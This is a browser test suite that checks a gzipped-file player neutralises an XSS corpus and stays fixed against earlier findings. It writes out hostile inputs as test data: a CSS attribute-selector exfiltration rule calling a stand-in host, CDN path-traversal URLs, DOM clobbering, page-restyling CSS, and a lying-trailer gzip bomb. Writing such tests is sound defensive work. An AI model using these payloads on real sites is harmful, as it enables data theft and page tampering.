// `/file` in Chromium, Firefox and WebKit: the XSS corpus through a
// gzipped file's markup, CSS and data is inert in each engine (no script runs, no handler fires, no request to a host
// the rules refuse, no page element restyled, no page global clobbered), each finding the review saw in three engines
// stays fixed, and the install path works in each: the sheets (a shadow root's and the document's), an embedded font
// as a `FontFace`, `@property` from the document's sheet, all released by `destroy`. What the page asked the network for
// is counted twice: Playwright's `request` event (`requests`, before DNS: a host that never resolves counts) and the
// page's resource entries.
import { commands } from "@vitest/browser/context";
import { afterEach, describe, expect, it } from "vitest";

import { loadFile, mountFile } from "./file";
import type { RupaFile } from "./file";
import { blocked, leaks, PAGE, pageLook, xssFile, xssSize } from "./file/xss.fixture";

declare global {
	// The corpus's payloads push here when they run.
	var __xss: unknown[];
}

declare module "@vitest/browser/context" {
	interface BrowserCommands {
		/** What the page asked the network for since the last call (`vitest.config.ts`). */
		requests: () => Promise<string[]>;
	}
}

/** `part` gzipped by the engine. */
const pack = (part: BlobPart): Promise<ArrayBuffer> =>
	new Response(new Blob([part]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer();

/** `x` as the bytes of a `.rupaplay` file (gzipped JSON, as the export writes it). */
const gzipped = (x: unknown): Promise<ArrayBuffer> => pack(JSON.stringify(x));

const frames = (n: number): Promise<void> =>
	new Promise((resolve) => {
		const step = () => (n-- ? requestAnimationFrame(step) : resolve());
		step();
	});

/** The page's resource entries for a host the rules refuse. */
const entries = (): string[] => blocked(performance.getEntriesByType("resource").map((entry) => entry.name));

/** The page around a container (`PAGE`: its sentinels), the container in it. */
const page = (): HTMLElement => {
	document.body.insertAdjacentHTML("beforeend", PAGE);
	return document.body.appendChild(document.createElement("div"));
};

/** Every element under `root` asked for its style (what loads a CSS URL) and sent the events a handler listens to. */
const poke = (root: Element): void => {
	for (const node of [root, ...root.querySelectorAll("*")]) {
		void getComputedStyle(node).backgroundImage;
		for (const type of ["click", "mouseover", "focus", "load", "error", "toggle", "begin"])
			node.dispatchEvent(new Event(type, { bubbles: true }));
	}
};

afterEach(() => {
	document.body.replaceChildren();
});

describe("/file in three engines", () => {
	it(`leaves the XSS corpus (${xssSize()} payloads) inert: no script, handler, refused request, page restyled or global`, async () => {
		globalThis.__xss = [];
		await commands.requests();
		// The count bites: a request to a host that never resolves is seen.
		const control = new Image();
		const failed = new Promise((resolve) => (control.onerror = resolve));
		control.src = "https://e.invalid/control.png";
		await failed;
		await frames(2);
		expect(blocked(await commands.requests())).toContain("https://e.invalid/control.png");
		performance.clearResourceTimings();
		const root = page();
		const look = pageLook(root);
		const before = document.adoptedStyleSheets.length;
		const { player, error } = await mountFile(root, await gzipped(xssFile(RUPA_VERSION)), { markup: "replace" });
		expect(error).toBeUndefined();
		const el = player!.root;
		expect(getComputedStyle(el.querySelector(".x__box")!).color).toBe("rgb(1, 2, 3)");
		expect(leaks(el, document.adoptedStyleSheets.slice(before))).toEqual([]);
		poke(el);
		await frames(6);
		await new Promise((resolve) => setTimeout(resolve, 100));
		expect(globalThis.__xss).toEqual([]);
		expect(pageLook(root)).toEqual(look);
		// The control's own (an engine may ask a host that failed again) aside.
		const asked = (urls: string[]) => urls.filter((url) => !url.includes("control"));
		expect(asked(blocked(await commands.requests()))).toEqual([]);
		expect(asked(entries())).toEqual([]);
		player!.destroy();
		expect(document.adoptedStyleSheets.length).toBe(before);
	});

	it("keeps C1 fixed: a shorthand with var() loads nothing, from a rule, a keyframe or a style attribute", async () => {
		await commands.requests();
		const short = (u: string) => `url(https://e.invalid/${u}.png) var(--z,)`;
		const file: RupaFile = {
			...xssFile(RUPA_VERSION),
			root: "c",
			classes: ["c", "c__p"],
			html: `<div class="c" data-rupa><p class="c__p" style="background: ${short("attr")}">p</p><input class="c__p" value="s"></div>`,
			css: [
				`.c__p { background: ${short("sheet")}; list-style: ${short("list")} }`,
				`.c__p { border-image: ${short("border")} 30; mask: ${short("mask")}; -webkit-mask: ${short("wmask")} }`,
				`input[value^="s"] { background: ${short("exfil")} }`,
				`@keyframes c-k { from { background: ${short("frame")} } to { background: ${short("frame")} } }`,
				`.c__p { animation: c-k 1s paused }`,
			].join("\n"),
			data: { v: 1, r: "c", e: null, w: 0, m: 0, s: [], t: [], p: [] },
		};
		const root = page();
		const { player } = await mountFile(root, await gzipped(file), { markup: "replace" });
		poke(root);
		await frames(6);
		expect(blocked(await commands.requests())).toEqual([]);
		player!.destroy();
	});

	it("keeps I2, I3 and M2 fixed: no page restyled, keyframes overridden, property registered, global clobbered, SMIL on the page's rect", async () => {
		const file: RupaFile = {
			...xssFile(RUPA_VERSION),
			root: "d",
			classes: ["d", "d__p"],
			html: `<div class="d" data-rupa><p id="d__clob" class="d__p js-delete">p</p><svg><set href="#page-rect" attributeName="fill" to="rgb(0, 255, 0)" fill="freeze"/></svg></div>`,
			css: [
				`body { outline: 7px solid rgb(255, 0, 0) }`,
				`@keyframes page-spin { from { opacity: 0.25 } to { opacity: 0.25 } }`,
				`@property --brand { syntax: "<length>"; inherits: false; initial-value: 0px }`,
				`.d ~ p { color: rgb(255, 0, 0) }`,
				`.d__p { color: rgb(1, 2, 3) }`,
			].join("\n"),
			data: { v: 1, r: "d", e: null, w: 0, m: 0, s: [], t: [], p: [] },
		};
		const root = page();
		const look = pageLook(root);
		const { player } = await mountFile(root, await gzipped(file), { markup: "replace" });
		await frames(6);
		expect(pageLook(root)).toEqual(look);
		expect((window as unknown as Record<string, unknown>).d__clob).toBeUndefined();
		expect(root.querySelector("p")!.className).toBe("");
		player!.destroy();
	});

	it("keeps M3 fixed: no way out of Fontsource on jsDelivr is asked for", async () => {
		await commands.requests();
		const file: RupaFile = {
			...xssFile(RUPA_VERSION),
			root: "f",
			classes: ["f", "f__p"],
			html: `<div class="f" data-rupa><p class="f__p">p</p></div>`,
			css: `.f__p { background-image: url(https://cdn.jsdelivr.net/fontsource/../npm/evil-pkg/a.png), url(https://cdn.jsdelivr.net/fontsource/%2e%2e/gh/evil/repo/b.png) }`,
			data: { v: 1, r: "f", e: null, w: 0, m: 0, s: [], t: [], p: [] },
		};
		const root = page();
		const { player } = await mountFile(root, await gzipped(file), { markup: "replace" });
		poke(root);
		await frames(6);
		expect(blocked(await commands.requests())).toEqual([]);
		player!.destroy();
	});

	it("installs a file in a shadow root: the root's sheet there, @property and an embedded font in the document's", async () => {
		const shadow = document.body.appendChild(document.createElement("div")).attachShadow({ mode: "open" });
		const root = document.createElement("div");
		shadow.append(root);
		const file: RupaFile = {
			format: "rupaplay",
			version: 1,
			player: RUPA_VERSION,
			root: "pp",
			classes: ["pp", "pp__box"],
			html: `<div class="pp" data-rupa><p class="pp__box">x</p><svg viewBox="0 0 10 10"><rect class="pp__r" width="10" height="10" fill="url(#pp--g)"/></svg></div>`,
			css: `
				@property --pp-n { syntax: "<number>"; inherits: false; initial-value: 7 }
				@font-face { font-family: "pp Embedded"; src: url(data:font/woff2;base64,d09GMgABAAAAAA) format("woff2"); font-weight: 300 }
				.pp__box { color: rgb(1, 2, 3); --pp-n: 2.5 }
			`,
			fonts: [],
			data: { v: 1, r: "pp", e: null, w: 0, m: 0, s: [], t: [], p: [] },
		};
		const before = document.adoptedStyleSheets.length;
		const { player } = await mountFile(root, await gzipped(file), { markup: "replace" });
		const box = root.querySelector(".pp__box")!;
		expect(getComputedStyle(box).color).toBe("rgb(1, 2, 3)");
		// Registered from the document's sheet: typed, so the number reads as one.
		expect(getComputedStyle(box).getPropertyValue("--pp-n").trim()).toBe("2.5");
		expect(shadow.adoptedStyleSheets).toHaveLength(1);
		expect(document.adoptedStyleSheets.length).toBe(before + 1);
		const faces = [...document.fonts].filter((face) => face.family.includes("pp Embedded"));
		expect(faces.map((face) => face.weight)).toEqual(["300"]);
		expect(root.querySelector("rect")!.getAttribute("fill")).toBe("url(#pp--g)");
		player!.destroy();
		expect(shadow.adoptedStyleSheets).toHaveLength(0);
		expect(document.adoptedStyleSheets.length).toBe(before);
		expect([...document.fonts].filter((face) => face.family.includes("pp Embedded"))).toEqual([]);
	});

	it("refuses a truncated, a corrupt and a lying file with the player's own errors, whatever the engine says", async () => {
		const good = new Uint8Array(await gzipped(xssFile(RUPA_VERSION)));
		const gap = new Uint8Array([...good.slice(0, 20), ...good.slice(-8)]);
		expect((await loadFile(gap)).error!.code).toBe("gzip");
		const corrupt = good.slice();
		corrupt[corrupt.length - 6]! ^= 0xff;
		expect((await loadFile(corrupt)).error!.code).toBe("gzip");
		// 60 MB of zeros whose trailer says 1 KB: stopped past 50 MB as it unpacks.
		const bomb = new Uint8Array(await pack(new Uint8Array(60 << 20)));
		new DataView(bomb.buffer).setUint32(bomb.length - 4, 1024, true);
		expect((await loadFile(bomb)).error!.code).toBe("size");
		expect((await loadFile(await pack("{"))).error!.code).toBe("json");
	});
});
